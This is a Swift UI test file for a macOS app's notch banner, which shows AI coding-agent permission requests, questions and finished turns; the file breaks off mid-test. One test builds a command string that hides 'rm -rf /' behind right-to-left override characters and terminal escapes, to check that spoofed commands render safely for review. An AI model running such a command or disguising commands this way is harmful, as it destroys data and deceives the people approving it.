import AppKit
import Foundation
import SwiftUI
import Testing
import IslandCore
@testable import IslandUI

// The agent banner that drops from the notch, tried with no real socket, app, clock or timer: the banner is drawn in a window
// that is never on screen, at the island's real frame under a notch 38 points tall, and clicked with real mouse events. The
// click gate reads a clock the test moves by hand, so nothing here waits on real time. What a button does is logged (or, for
// the wired banner, is what the controller over fakes wrote back to which connection).
//
// The rule every test leans on: a click can only answer the card that is drawn, only through its own button, at most once, and
// never in the moment after the banner appeared or its card changed. Everything else on the banner answers nothing.

// MARK: Fixtures

private let terminal = "com.apple.Terminal"
private let helper = "/Applications/Island.app/Contents/MacOS/island-hook"
private let socket = "/Users/someone/Library/Application Support/Island/agents/s"
/// The notch of a 14-inch MacBook Pro: what the closed island leaves free above the banner.
private let notchInset: CGFloat = 38

private final class Clock {
    var now = Date(timeIntervalSinceReferenceDate: 800_000_000)
    func advance(_ seconds: TimeInterval) { now = now.addingTimeInterval(seconds) }
    /// Past the click gate.
    func later() { advance(AnswerGate.seconds + 0.05) }
}

/// A card. The session (which decides the colour of the banner's bar) is the same unless `session` says otherwise, so two
/// pictures that differ in one word differ only where that word is.
private func card(_ kind: AgentCardKind, id: String = UUID().uuidString, session: String = "s1", label: String = "billing-api",
                  cwd: String = "/Users/someone/work/billing-api", tool: String = "Bash", detail: String = "npm test",
                  app: String? = terminal, options: [String] = [], answerable: Bool = false) -> AgentCard {
    let title: String
    switch kind {
    case .permission: title = "wants to use \(tool)"
    case .question: title = "asks a question"
    case .finished: title = "finished"
    }
    return AgentCard(id: id, kind: kind, session: AgentSessionInfo(sessionID: session, cwd: cwd, appBundleID: app),
                     label: label, title: title, detail: kind == .finished ? "" : detail, options: options, answerable: answerable,
                     connection: kind == .finished ? nil : 7, createdAt: Date(timeIntervalSinceReferenceDate: 800_000_000))
}

/// What the buttons did, in order.
private final class TapLog {
    var taps: [String] = []
}

/// A banner whose every button writes to `log`.
private func banner(_ card: AgentCard, more: Int = 0, gate: AnswerGate, log: TapLog) -> AgentBanner {
    AgentBanner(card: card, more: more, gate: gate,
                onAllow: { log.taps.append("allow") },
                onDeny: { log.taps.append("deny") },
                onAnswer: { log.taps.append("answer:\($0)") },
                onOpen: { log.taps.append("open") },
                onDismiss: { log.taps.append("dismiss") })
}

/// The banner as the closed island draws it: the island's black shape at the banner's real frame, the banner under the notch.
private struct ClosedIsland: View {
    let banner: AgentBanner

    var body: some View {
        let size = NotchGeometry.agentBannerSize(for: banner.card)
        ZStack(alignment: .top) {
            NotchShape(topRadius: NotchShape.expanded.top, bottomRadius: NotchShape.expanded.bottom).fill(Color.black)
            banner.inClosedIsland(topInset: notchInset)
        }
        .frame(width: size.width, height: size.height, alignment: .top)
    }
}

/// The banner over the top of the open island (or the focus card). Under it the whole island is one big button that logs
/// "under", standing for the tab bar and the tab the banner covers.
private struct OpenIsland: View {
    let banner: AgentBanner
    let log: TapLog

    var body: some View {
        Button { log.taps.append("under") } label: {
            Color.black.contentShape(Rectangle())
        }
        .buttonStyle(.plain)
        .frame(width: IslandMetrics.expandedSize.width, height: IslandMetrics.expandedSize.height)
        .overlay(alignment: .top) { banner.inOpenIsland(topPadding: notchInset + 6) }
    }
}

/// The biggest frame a banner has (a permission's): room for every kind.
private let biggest = CGSize(width: 440, height: 184)

/// A flat patch of colour in a picture of the view: a button, the command's box. Points, top-left origin.
private struct Patch {
    var rect: CGRect
    var red: CGFloat
    var green: CGFloat
    var blue: CGFloat

    var isGrey: Bool { abs(red - green) < 0.02 && abs(green - blue) < 0.02 }
    var level: CGFloat { (red + green + blue) / 3 }
}

// MARK: A screen to look at and click (copied from AgentsTabTests, whose helper is private, and cut down; it can also host
// the panel's own content view, so a click goes through the island's real mouse handling)

@MainActor
private final class Screen {
    /// The hosting view: flipped, so its points are top-left, as `Patch` is.
    let view: NSView
    let window: NSWindow
    let scale: CGFloat
    static let marker = Color(red: 0, green: 1, blue: 0)

    convenience init<V: View>(_ content: V, size: CGSize = biggest, room: CGSize = .zero, marked: Bool = false) {
        let framed = (marked ? AnyView(content.background(Screen.marker)) : AnyView(content))
            .frame(width: size.width, height: size.height, alignment: .topLeading)
            .frame(width: size.width + room.width, height: size.height + room.height, alignment: .topLeading)
        let host = NSHostingView(rootView: framed.background(Color.black).preferredColorScheme(.dark))
        host.frame = CGRect(origin: .zero, size: CGSize(width: size.width + room.width, height: size.height + room.height))
        self.init(host: host, root: host)
    }

    /// `root` is the window's content view and `host` the hosting view inside it (the same view, or the panel's content view
    /// around a hosting view, as `IslandPanelController` builds it).
    init(host: NSView, root: NSView) {
        view = host
        window = NSWindow(contentRect: root.frame, styleMask: [.borderless], backing: .buffered, defer: false)
        window.isReleasedWhenClosed = false                         // ARC owns it (closing would release it a second time)
        window.contentView = root
        window.setFrameOrigin(NSPoint(x: -20_000, y: -20_000))
        window.orderFront(nil)
        scale = max(window.backingScaleFactor, 1)
        settle()
    }

    deinit {
        MainActor.assumeIsolated { window.close() }
    }

    /// Lets the view catch up with the model with layout passes (the run loop is NOT pumped).
    func settle() {
        for _ in 0..<3 {
            view.needsLayout = true
            view.layoutSubtreeIfNeeded()
            view.displayIfNeeded()
            window.displayIfNeeded()
        }
    }

    func snapshot() -> NSBitmapImageRep {
        settle()
        // A view of no size has no picture: one black pixel then, so a test fails instead of crashing.
        guard let rep = view.bitmapImageRepForCachingDisplay(in: view.bounds) else {
            return NSBitmapImageRep(bitmapDataPlanes: nil, pixelsWide: 1, pixelsHigh: 1, bitsPerSample: 8, samplesPerPixel: 4, hasAlpha: true,
                                    isPlanar: false, colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0)!
        }
        view.cacheDisplay(in: view.bounds, to: rep)
        return rep
    }

    /// Every flat patch of colour at least `minWidth` points wide, top to bottom, left to right.
    func patches(minWidth: CGFloat = 8) -> [Patch] {
        let rep = snapshot()
        guard let data = rep.bitmapData else { return [] }
        let width = rep.pixelsWide, height = rep.pixelsHigh, samples = rep.samplesPerPixel, stride = rep.bytesPerRow
        let minRun = Int(minWidth * scale)
        struct Open { var minX: Int; var maxX: Int; var top: Int; var bottom: Int; var r: Int; var g: Int; var b: Int }
        func close(_ r: Int, _ g: Int, _ b: Int, _ r2: Int, _ g2: Int, _ b2: Int) -> Bool { abs(r - r2) < 4 && abs(g - g2) < 4 && abs(b - b2) < 4 }
        var open: [Open] = []
        var done: [Open] = []
        for y in 0..<height {
            let row = data + y * stride
            var runs: [Open] = []
            var start = 0
            var r = Int(row[0]), g = Int(row[1]), b = Int(row[2])
            for x in 1...width {
                var ends = x == width
                if !ends {
                    let p = row + x * samples
                    ends = !close(Int(p[0]), Int(p[1]), Int(p[2]), r, g, b)
                }
                guard ends else { continue }
                if x - start >= minRun, r + g + b > 13 { runs.append(Open(minX: start, maxX: x - 1, top: y, bottom: y, r: r, g: g, b: b)) }
                start = x
                if x < width {
                    let p = row + x * samples
                    r = Int(p[0]); g = Int(p[1]); b = Int(p[2])
                }
            }
            var next: [Open] = []
            var used = Set<Int>()
            for run in runs {
                if let i = open.indices.first(where: { !used.contains($0) && close(open[$0].r, open[$0].g, open[$0].b, run.r, run.g, run.b)
                                                        && run.minX <= open[$0].maxX && run.maxX >= open[$0].minX }) {
                    used.insert(i)
                    var box = open[i]
                    box.minX = min(box.minX, run.minX)
                    box.maxX = max(box.maxX, run.maxX)
                    box.bottom = y
                    next.append(box)
                } else {
                    next.append(run)
                }
            }
            for (i, box) in open.enumerated() where !used.contains(i) { done.append(box) }
            open = next
        }
        done.append(contentsOf: open)
        return done.map {
            Patch(rect: CGRect(x: CGFloat($0.minX) / scale, y: CGFloat($0.top) / scale, width: CGFloat($0.maxX - $0.minX + 1) / scale,
                               height: CGFloat($0.bottom - $0.top + 1) / scale),
                  red: CGFloat($0.r) / 255, green: CGFloat($0.g) / 255, blue: CGFloat($0.b) / 255)
        }.sorted { ($0.rect.minY, $0.rect.minX) < ($1.rect.minY, $1.rect.minX) }
    }

    /// Whether anything but the black page is drawn outside `rect` (points).
    func hasInk(outside rect: CGRect) -> Bool {
        let rep = snapshot()
        guard let data = rep.bitmapData else { return false }
        for y in 0..<rep.pixelsHigh {
            for x in 0..<rep.pixelsWide where !rect.contains(CGPoint(x: (CGFloat(x) + 0.5) / scale, y: (CGFloat(y) + 0.5) / scale)) {
                let p = data + y * rep.bytesPerRow + x * rep.samplesPerPixel
                if Int(p[0]) + Int(p[1]) + Int(p[2]) > 30 { return true }
            }
        }
        return false
    }

    /// How many pixels inside `rect` are (nearly) `colour`.
    func pixels(of colour: Color, in rect: CGRect) -> Int {
        let rep = snapshot()
        guard let data = rep.bitmapData, let target = NSColor(colour).usingColorSpace(.sRGB) else { return 0 }
        let want = [target.redComponent, target.greenComponent, target.blueComponent].map { Int(($0 * 255).rounded()) }
        var count = 0
        let (top, bottom) = (max(Int(rect.minY * scale), 0), min(Int(rect.maxY * scale), rep.pixelsHigh))
        let (left, right) = (max(Int(rect.minX * scale), 0), min(Int(rect.maxX * scale), rep.pixelsWide))
        guard top < bottom, left < right else { return 0 }
        for y in top..<bottom {
            for x in left..<right {
                let p = data + y * rep.bytesPerRow + x * rep.samplesPerPixel
                if (0..<3).allSatisfy({ abs(Int(p[$0]) - want[$0]) < 12 }) { count += 1 }
            }
        }
        return count
    }

    /// Whether every pixel inside `rect` is the same colour (nothing is drawn there but a background).
    func isFlat(_ rect: CGRect) -> Bool {
        let rep = snapshot()
        guard let data = rep.bitmapData else { return false }
        let (top, bottom) = (max(Int(rect.minY * scale), 0), min(Int(rect.maxY * scale), rep.pixelsHigh))
        let (left, right) = (max(Int(rect.minX * scale), 0), min(Int(rect.maxX * scale), rep.pixelsWide))
        guard top < bottom, left < right else { return false }       // outside the picture: not a flat patch of it
        let first = data + top * rep.bytesPerRow + left * rep.samplesPerPixel
        let (r, g, b) = (Int(first[0]), Int(first[1]), Int(first[2]))
        for y in top..<bottom {
            for x in left..<right {
                let p = data + y * rep.bytesPerRow + x * rep.samplesPerPixel
                if abs(Int(p[0]) - r) > 3 || abs(Int(p[1]) - g) > 3 || abs(Int(p[2]) - b) > 3 { return false }
            }
        }
        return true
    }

    /// A real click (mouse down, mouse up) at a point of the view.
    func click(_ point: CGPoint) {
        // One short turn of the run loop first: on macOS 15 a button that has just appeared (a new view identity) only takes clicks
        // after the hosting view has had one, which the layout passes of `settle` do not give it.
        RunLoop.current.run(mode: .default, before: Date(timeIntervalSinceNow: 0.03))
        // (A hosting view is not flipped on every macOS: say where the point is in the view's own coordinates either way.)
        let own = view.isFlipped ? point : CGPoint(x: point.x, y: view.bounds.height - point.y)
        let location = view.convert(own, to: nil)
        for type in [NSEvent.EventType.leftMouseDown, .leftMouseUp] {
            let event = NSEvent.mouseEvent(with: type, location: location, modifierFlags: [], timestamp: ProcessInfo.processInfo.systemUptime,
                                           windowNumber: window.windowNumber, context: nil, eventNumber: 0, clickCount: 1, pressure: 1)!
            window.sendEvent(event)
        }
        settle()
    }

    func click(_ patch: Patch) { click(CGPoint(x: patch.rect.midX, y: patch.rect.midY)) }
}

/// Where two pictures of the same size differ (points), or nil when they are the same.
private func changes(_ a: NSBitmapImageRep, _ b: NSBitmapImageRep, scale: CGFloat) -> CGRect? {
    guard a.pixelsWide == b.pixelsWide, a.pixelsHigh == b.pixelsHigh, let da = a.bitmapData, let db = b.bitmapData else { return nil }
    var minX = Int.max, maxX = -1, minY = Int.max, maxY = -1
    for y in 0..<a.pixelsHigh {
        for x in 0..<a.pixelsWide {
            let i = y * a.bytesPerRow + x * a.samplesPerPixel
            if (0..<3).contains(where: { abs(Int(da[i + $0]) - Int(db[i + $0])) > 6 }) {
                minX = min(minX, x); maxX = max(maxX, x); minY = min(minY, y); maxY = max(maxY, y)
            }
        }
    }
    return maxX < 0 ? nil : CGRect(x: CGFloat(minX) / scale, y: CGFloat(minY) / scale, width: CGFloat(maxX - minX + 1) / scale,
                                   height: CGFloat(maxY - minY + 1) / scale)
}

@MainActor
private func changes(_ a: Screen, _ b: Screen) -> CGRect? { changes(a.snapshot(), b.snapshot(), scale: a.scale) }

private extension Array where Element == Patch {
    /// Buttons: a pill of 21 to 30 points high, the accent or a plain pill's grey.
    var buttons: [Patch] {
        filter {
            $0.rect.height >= 21 && $0.rect.height <= 30 && $0.rect.width >= 40 && $0.rect.width < 400
                && (!$0.isGrey || ($0.level > 0.1 && $0.level < 0.3))
        }
    }

    /// Allow (the only prominent button a banner has).
    var accentButtons: [Patch] { buttons.filter { !$0.isGrey && $0.red > 0.8 } }

    /// The box the command is shown in.
    var commandBoxes: [Patch] { filter { $0.isGrey && abs($0.level - 0.06) < 0.025 && $0.rect.height >= 40 && $0.rect.width >= 150 } }
}

/// `items[index]`, or a failed expectation (never a crash) when there are fewer.
private func pick<T>(_ items: [T], _ index: Int, sourceLocation: SourceLocation = #_sourceLocation) throws -> T {
    try #require(items.indices.contains(index) ? items[index] : nil, "expected at least \(index + 1), found \(items.count)", sourceLocation: sourceLocation)
}

/// The content area of the closed island's banner (under the notch, inside the island's padding), in the island's points.
private func contentArea(for card: AgentCard) -> CGRect {
    let size = NotchGeometry.agentBannerSize(for: card)
    let top = notchInset + AgentBanner.closedTopGap
    return CGRect(x: AgentBanner.closedSideInset, y: top, width: size.width - 2 * AgentBanner.closedSideInset,
                  height: size.height - top - AgentBanner.closedBottomGap)
}

/// The line under a permission banner's command box (the scroll cue, what was cut): from the content's left edge (after the
/// coloured bar, under the tool's tag) to the box's right edge.
private func infoLineRect(under box: Patch) -> CGRect {
    let left = AgentBanner.closedSideInset + AgentBanner.barColumn
    return CGRect(x: left, y: box.rect.maxY + 1, width: box.rect.maxX - left, height: AgentCommandBox.infoHeight + 2)
}

/// The middle of the small X at the end of the header row.
private func closeButton(for card: AgentCard) -> CGPoint {
    let area = contentArea(for: card)
    return CGPoint(x: area.maxX - AgentBanner.closeSize / 2, y: area.minY + AgentBanner.headerHeight / 2)
}

// MARK: Controller over fakes (copied in short from AgentsControllerTests, whose rig is private)

private func json(_ object: [String: Any]) -> Data {
    try! JSONSerialization.data(withJSONObject: object, options: [.sortedKeys])
}

private func permission(session: String, command: String = "touch a", app: String? = terminal) -> AgentWireMessage {
    let root: [String: Any] = ["session_id": session, "cwd": "/Users/someone/work/\(session)", "hook_event_name": "PermissionRequest",
                               "tool_name": "Bash", "tool_input": ["command": command]]
    return AgentWireMessage(hookEvent: "PermissionRequest", payload: json(root), terminalBundleID: app, blocking: true,
                            timeoutSeconds: 600, attended: true)
}

/// A reporting hook (nothing waits on it).
private func report(_ event: String, session: String, fields: [String: Any] = [:], app: String? = terminal) -> AgentWireMessage {
    var root: [String: Any] = ["session_id": session, "cwd": "/Users/someone/work/\(session)", "hook_event_name": event]
    root.merge(fields) { $1 }
    return AgentWireMessage(hookEvent: event, payload: json(root), terminalBundleID: app, blocking: false, timeoutSeconds: 0, attended: true)
}

private func question(session: String, text: String, options: [String], app: String? = terminal) -> AgentWireMessage {
    let questions: [[String: Any]] = [["question": text, "header": "Pick", "options": options.map { ["label": $0, "description": "about \($0)"] },
                                       "multiSelect": false]]
    let root: [String: Any] = ["session_id": session, "cwd": "/Users/someone/work/\(session)", "hook_event_name": "PermissionRequest",
                               "tool_name": "AskUserQuestion", "tool_input": ["questions": questions]]
    return AgentWireMessage(hookEvent: "PermissionRequest", payload: json(root), terminalBundleID: app, blocking: true,
                            timeoutSeconds: 600, attended: true)
}

@MainActor
private final class FakeTimers {
    final class Entry {
        let date: Date
        let action: @MainActor () -> Void
        var cancelled = false
        var fired = false
        init(date: Date, action: @escaping @MainActor () -> Void) {
            self.date = date
            self.action = action
        }
    }
    private(set) var entries: [Entry] = []

    func schedule(_ date: Date, _ action: @escaping @MainActor () -> Void) -> () -> Void {
        let entry = Entry(date: date, action: action)
        entries.append(entry)
        return { entry.cancelled = true }
    }

    var active: [Entry] { entries.filter { !$0.cancelled && !$0.fired } }
}

@MainActor
private final class FakeServer: AgentServing {
    var onMessage: (@Sendable (AgentConnectionID, AgentWireMessage) -> Void)?
    var onClose: (@Sendable (AgentConnectionID) -> Void)?
    var open: Set<AgentConnectionID> = []
    private(set) var replies: [(reply: AgentWireReply, id: AgentConnectionID)] = []

    func start() throws {}
    func stop() { open = [] }
    func reply(_ r: AgentWireReply, to id: AgentConnectionID) -> Bool {
        replies.append((r, id))
        return open.remove(id) != nil
    }
}

@MainActor
private final class FakeApps: AgentAppSwitching {
    var frontmostBundleID: String?
    private(set) var raised: [String] = []
    func bringToFront(bundleID: String) -> Bool {
        raised.append(bundleID)
        return true
    }
}

@MainActor
private final class Rig {
    let clock = Clock()
    let timers = FakeTimers()
    let server = FakeServer()
    let apps = FakeApps()
    let model: IslandModel
    let controller: AgentsController
    let folder: URL
    let gate: AnswerGate
    private var nextConnection: AgentConnectionID = 500

    init() {
        folder = FileManager.default.temporaryDirectory.appendingPathComponent("agent-banner-\(UUID().uuidString)", isDirectory: true)
        try! FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        model = IslandModel(settings: SettingsStore(store: FileStore(url: folder.appendingPathComponent("island-settings.json"),
                                                                     defaultValue: IslandCore.Settings())))
        let clock = self.clock
        let timers = self.timers
        gate = AnswerGate(now: { clock.now })
        controller = AgentsController(
            model: model, server: server, settingsFile: folder.appendingPathComponent("claude/settings.json"), helperPath: helper,
            socketPath: socket, apps: apps, label: { "Label \($0.sessionID)" }, now: { clock.now },
            schedule: { date, action in timers.schedule(date, action) }, isMissionControlActive: { false })
        controller.start()
    }

    deinit { try? FileManager.default.removeItem(at: folder) }

    /// A message arrives on a new connection (a blocking one waits on it); returns that connection.
    @discardableResult
    func send(_ message: AgentWireMessage) -> AgentConnectionID {
        nextConnection += 1
        if message.blocking { server.open.insert(nextConnection) }
        controller.handle(message: message, from: nextConnection)
        return nextConnection
    }

    func close(_ id: AgentConnectionID) {
        server.open.remove(id)
        controller.handleClose(id)
    }

    func card(_ id: AgentConnectionID) -> AgentCard? { controller.pending.first { $0.connection == id } }

    /// The island's banner as RootView builds it, from the model and wired to the controller (nil when none is up).
    func wiredBanner() -> AgentBanner? {
        model.agentBanner.map { AgentBanner.wired(card: $0, more: model.agentMoreCount, gate: gate, agents: controller, model: model) }
    }

    var sent: [AgentConnectionID] { server.replies.map(\.id) }
}

// MARK: A permission request

@Test @MainActor func aPermissionBannerShowsSessionNameFolderToolAndCommandWithAllowAndDenyAndMoreCount() throws {
    let request = card(.permission, label: "billing-api work", cwd: "/Users/someone/work/billing-api", detail: "npm test")
    let words = AgentBannerSummary(request, more: 2)
    #expect(words.name == "billing-api work" && words.folder == "billing-api" && words.tool == "Bash")
    #expect(words.display == AgentCommandDisplay("npm test") && words.display?.text == "npm test" && words.display?.wasCut == false)
    #expect(words.moreText == "+2 waiting", "requests waiting, never to be read as more of something else")
    #expect(AgentBannerSummary(request, more: 0).moreText == nil && AgentBannerSummary(request, more: 1).moreText == "+1 waiting")
    #expect(NotchGeometry.agentBannerSize(for: request) == CGSize(width: 440, height: 184))

    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })
    let log = TapLog()
    func shot(_ c: AgentCard, more: Int = 2) -> Screen { Screen(ClosedIsland(banner: banner(c, more: more, gate: gate, log: log))) }
    let screen = shot(request)
    let patches = screen.patches()
    let area = contentArea(for: request)

    // Allow (the accent, first) and Deny; nothing else that looks like a button.
    let buttons = patches.buttons
    #expect(buttons.count == 2 && patches.accentButtons.count == 1, "buttons: \(buttons.map(\.rect))")
    #expect(try pick(patches.accentButtons, 0).rect == buttons.first?.rect, "Allow comes first")
    #expect(buttons.allSatisfy { area.contains($0.rect) }, "every button is inside the banner")
    // The command in its box, under the header and over the buttons.
    let box = try pick(patches.commandBoxes, 0)
    #expect(box.rect.minY > area.minY + AgentBanner.headerHeight && buttons.allSatisfy { $0.rect.minY > box.rect.maxY })
    #expect(!screen.isFlat(box.rect.insetBy(dx: 3, dy: 3)), "the command is written in the box")

    // Each piece is drawn where it belongs: change one thing, and only its own place changes.
    let header = CGRect(x: area.minX, y: area.minY, width: area.width, height: AgentBanner.headerHeight)
    let name = try #require(changes(screen, shot(card(.permission, label: "web-shop", cwd: "/Users/someone/work/billing-api"))), "the name is drawn")
    #expect(header.insetBy(dx: -2, dy: -2).contains(name), "the name is in the header row: \(name)")
    let folder = try #require(changes(screen, shot(card(.permission, label: "billing-api work", cwd: "/Users/someone/work/other-folder"))),
                              "the folder is drawn")
    #expect(header.insetBy(dx: -2, dy: -2).contains(folder), "the folder is in the header row: \(folder)")
    let command = try #require(changes(screen, shot(card(.permission, label: "billing-api work", detail: "rm -rf build"))), "the command is drawn")
    #expect(box.rect.contains(command), "the command is inside its box: \(command)")
    let tool = try #require(changes(screen, shot(card(.permission, label: "billing-api work", tool: "Edit"))), "the tool is drawn")
    #expect(tool.minX < box.rect.minX && tool.minX <= area.minX + 24 && tool.minY >= box.rect.minY - 1 && tool.maxY <= box.rect.maxY + 1,
            "the tool's tag starts the command's row, in front of the box (a longer name moves the box along): \(tool)")
    #expect(changes(screen, shot(card(.permission, session: "another session", label: "billing-api work"))) != nil,
            "the bar has the session's colour")
    let more = try #require(changes(screen, shot(request, more: 0)), "the +2 more is drawn")
    #expect(header.insetBy(dx: -2, dy: -2).contains(more) && more.minX > header.midX, "the count is at the end of the header row: \(more)")

    // Allow answers it, once.
    clock.later()
    screen.click(try pick(patches.accentButtons, 0))
    screen.click(try pick(patches.accentButtons, 0))
    #expect(log.taps == ["allow"])
}

// MARK: A question

@Test @MainActor func aQuestionBannerShowsTheQuestionAndOneButtonPerOptionWhenAnswerableAndOnlyANoteOtherwiseNeverAllowOrDeny() throws {
    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })
    let log = TapLog()

    let answerable = card(.question, detail: "Which colour do you prefer?", options: ["Red", "Green", "Blue"], answerable: true)
    #expect(AgentBannerSummary(answerable, more: 0).question == "Which colour do you prefer?")
    let screen = Screen(ClosedIsland(banner: banner(answerable, gate: gate, log: log)))
    let patches = screen.patches()
    #expect(patches.buttons.count == 3 && patches.accentButtons.isEmpty, "Red, Green, Blue; never Allow: \(patches.buttons.map(\.rect))")
    #expect(patches.commandBoxes.isEmpty, "a question has no command box")
    // The question is drawn above the buttons.
    let other = Screen(ClosedIsland(banner: banner(card(.question, detail: "Which size do you need?", options: ["Red", "Green", "Blue"], answerable: true),
                                                   gate: gate, log: log)))
    let text = try #require(changes(screen, other), "the question is drawn")
    #expect(text.maxY < (patches.buttons.map(\.rect.minY).min() ?? 0) && text.minY > contentArea(for: answerable).minY + AgentBanner.headerHeight - 1,
            "between the header and the buttons: \(text)")
    clock.later()
    screen.click(try pick(patches.buttons, 1))
    #expect(log.taps == ["answer:Green"], "an option answers with that option")

    // One Island cannot answer (several parts or multi-select): no button at all, only a word that says where to answer.
    let notAnswerable = card(.question, detail: "One?\nTwo?", options: ["A", "B", "C"], answerable: false)
    let terminalOnly = Screen(ClosedIsland(banner: banner(notAnswerable, gate: gate, log: log)))
    let only = terminalOnly.patches()
    #expect(only.buttons.isEmpty && only.accentButtons.isEmpty, "no button: \(only.buttons.map(\.rect))")
    // The note is drawn where the buttons of the same question, answerable, would start.
    let twin = Screen(ClosedIsland(banner: banner(card(.question, detail: "One?\nTwo?", options: ["Red", "Green", "Blue"], answerable: true),
                                                  gate: gate, log: log)))
    let firstButton = try pick(twin.patches().buttons, 0)
    #expect(!terminalOnly.isFlat(firstButton.rect), "the note \"\(AgentCardOffer.terminalNote)\" is drawn in the buttons' row")
    clock.later()
    terminalOnly.click(firstButton)
    #expect(log.taps == ["answer:Green"], "a click on the note answers nothing")
}

// MARK: A finished turn

@Test @MainActor func aFinishedBannerShowsAGreenTickAndTheSessionName() throws {
    let done = card(.finished, label: "billing-api")
    let words = AgentBannerSummary(done, more: 0)
    #expect(words.finishedTitle == "billing-api finished")
    #expect(AgentBannerSummary(done, more: 2).moreText == "+2 waiting", "on a finished banner too: requests waiting, not more finished turns")
    #expect(NotchGeometry.agentBannerSize(for: done) == CGSize(width: 380, height: 104))
    let gate = AnswerGate()
    let log = TapLog()
    let screen = Screen(ClosedIsland(banner: banner(done, gate: gate, log: log)), size: CGSize(width: 380, height: 104))
    let patches = screen.patches()
    let area = contentArea(for: done)
    #expect(patches.buttons.isEmpty && patches.commandBoxes.isEmpty, "nothing to answer, no command")
    let tick = CGRect(x: area.minX, y: area.minY, width: 40, height: area.height)
    // A filled green disc (about 130 square points of green once the tick is cut out of it), not a thin ring or a dot.
    let green = screen.pixels(of: IslandTheme.tasks, in: tick)
    #expect(CGFloat(green) > 78 * screen.scale * screen.scale, "the green tick at the start: \(green) green pixels at scale \(screen.scale)")
    let name = try #require(changes(screen, Screen(ClosedIsland(banner: banner(card(.finished, label: "web-shop"), gate: gate, log: log)),
                                                    size: CGSize(width: 380, height: 104))), "the name is drawn")
    #expect(name.minX > tick.minX + 8 && name.maxY <= area.minY + AgentBanner.headerHeight + 2, "after the tick, on its one line: \(name)")
}

// MARK: No terminal

@Test @MainActor func noBannerHasAnOpenInTerminalButtonWhetherOrNotItsTerminalIsKnown() throws {
    // There is no Open in terminal button: a banner has the same buttons for a session whose terminal Island knows as for one it
    // does not (tmux, ssh).
    let gate = AnswerGate()
    let log = TapLog()
    func buttonCount(_ c: AgentCard) -> Int { Screen(ClosedIsland(banner: banner(c, gate: gate, log: log))).patches().buttons.count }
    let long = String(repeating: "z", count: 5_000)
    for app in [terminal, nil] as [String?] {
        let known = app == nil ? "no terminal known" : "terminal known"
        #expect(buttonCount(card(.permission, app: app)) == 2, "Allow and Deny only, \(known)")
        #expect(buttonCount(card(.permission, detail: long, app: app)) == 1, "Deny only for a command too long to review, \(known)")
        #expect(buttonCount(card(.question, app: app, options: ["Red", "Blue"], answerable: true)) == 2, "the options only, \(known)")
        #expect(buttonCount(card(.question, app: app, options: ["A", "B"], answerable: false)) == 0,
                "only the note that says to answer in the terminal, \(known)")
    }
}

@Test @MainActor func aNameOfStackedCombiningMarksStaysInsideTheHeaderRow() throws {
    // Hundreds of marks stacked above and below one letter would draw far over the notch and the command box: the header clips.
    let stacked = String(repeating: "e" + String(repeating: "\u{0301}\u{0316}", count: 60), count: 3) + " session"
    let gate = AnswerGate()
    let log = TapLog()
    let plain = Screen(ClosedIsland(banner: banner(card(.permission, label: "e session"), gate: gate, log: log)))
    let marks = Screen(ClosedIsland(banner: banner(card(.permission, label: stacked), gate: gate, log: log)))
    let area = contentArea(for: card(.permission))
    let header = CGRect(x: area.minX, y: area.minY, width: area.width, height: AgentBanner.headerHeight)
    let change = try #require(changes(plain, marks), "the name is drawn")
    #expect(header.insetBy(dx: -1, dy: -1).contains(change), "the marks stay in the header row: \(change) in \(header)")
}

// MARK: Allow is a deliberate click

/// Words in source text that would make a button the default one, or bind it to the keyboard.
private func keyBindings(in text: String) -> [String] {
    [".keyboardShortcut(", ".defaultAction", "keyboardShortcut", "@FocusState", ".focused(", ".defaultFocus", ".onSubmit", ".onKeyPress", ".onExitCommand"]
        .filter { text.contains($0) }
}

@Test func thereIsNoDefaultButtonAndNoKeyboardShortcutOnAllow() throws {
    let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
    // Every file of the Agents views, whatever is added later (the command box's file too).
    let folder = root.appendingPathComponent("Sources/IslandUI/Agents")
    let names = try FileManager.default.contentsOfDirectory(atPath: folder.path).filter { $0.hasSuffix(".swift") }.sorted()
    for required in ["AgentBanner.swift", "AgentCardActions.swift", "AgentCommandBox.swift", "AgentsTab.swift"] {
        #expect(names.contains(required), "\(required) is checked")
    }
    for name in names {
        let text = try String(contentsOf: folder.appendingPathComponent(name), encoding: .utf8)
        #expect(text.count > 500, "\(name): read the real file")
        #expect(keyBindings(in: text).isEmpty, "\(name) binds a button to a key: \(keyBindings(in: text))")
    }
    // The banner's own button (the X) takes no keyboard focus either, and the banner wires nothing to Return.
    let banner = try String(contentsOf: root.appendingPathComponent("Sources/IslandUI/Agents/AgentBanner.swift"), encoding: .utf8)
    #expect(banner.contains(".focusable(false)"), "AgentBanner.swift: its button is not focusable")
    #expect(!banner.contains(".return") && !banner.contains("\\r"), "AgentBanner.swift: nothing about the Return key")
    // The guard itself can fail.
    #expect(keyBindings(in: "Button(\"Allow\") {}.keyboardShortcut(.defaultAction)") == [".keyboardShortcut(", ".defaultAction", "keyboardShortcut"])
    #expect(keyBindings(in: "PillButton(title: \"Allow\") {}") == [])
}

// MARK: Long and odd text

@Test @MainActor func aTwentyThousandCharacterCommandAndOddTextStayInsideTheBannerFrame() throws {
    let oddLabel = "\u{1B}[31m\u{7}\u{202E}live\u{202C} \u{2067}x\u{2069} שלום مرحبا 🙂👨‍👩‍👧‍👦 " + String(repeating: "long ", count: 600)
        + "\nline two\r\nline three"
    let command = "\u{1B}[31m\u{7}\u{202E}echo\u{202C} \u{2066}start\u{2069}\t\n" + String(repeating: "echo 0123456789; ", count: 1_200)
        + "\n\u{1B}[2J\u{202E}rm -rf /\u{202C} שלום 🚀"
    #expect(command.count > 20_000)
    let oddFolder = "/Users/someone/\u{202E}krow\u{202C}/" + String(repeating: "deep-", count: 100) + "\nnext"
    let cards = [
        card(.permission, label: oddLabel, cwd: oddFolder, tool: "mcp__some_server__some_really_long_tool_name_that_goes_on", detail: command),
        card(.question, label: oddLabel, cwd: oddFolder, detail: command, options: (1...8).map { "Option \($0) " + String(repeating: "W", count: 40) },
             answerable: true),
        card(.question, label: oddLabel, cwd: oddFolder, detail: command, options: ["A", "B"], answerable: false),
        card(.finished, label: oddLabel, cwd: oddFolder),
    ]
    let gate = AnswerGate()
    let log = TapLog()
    for c in cards {
        let size = NotchGeometry.agentBannerSize(for: c)
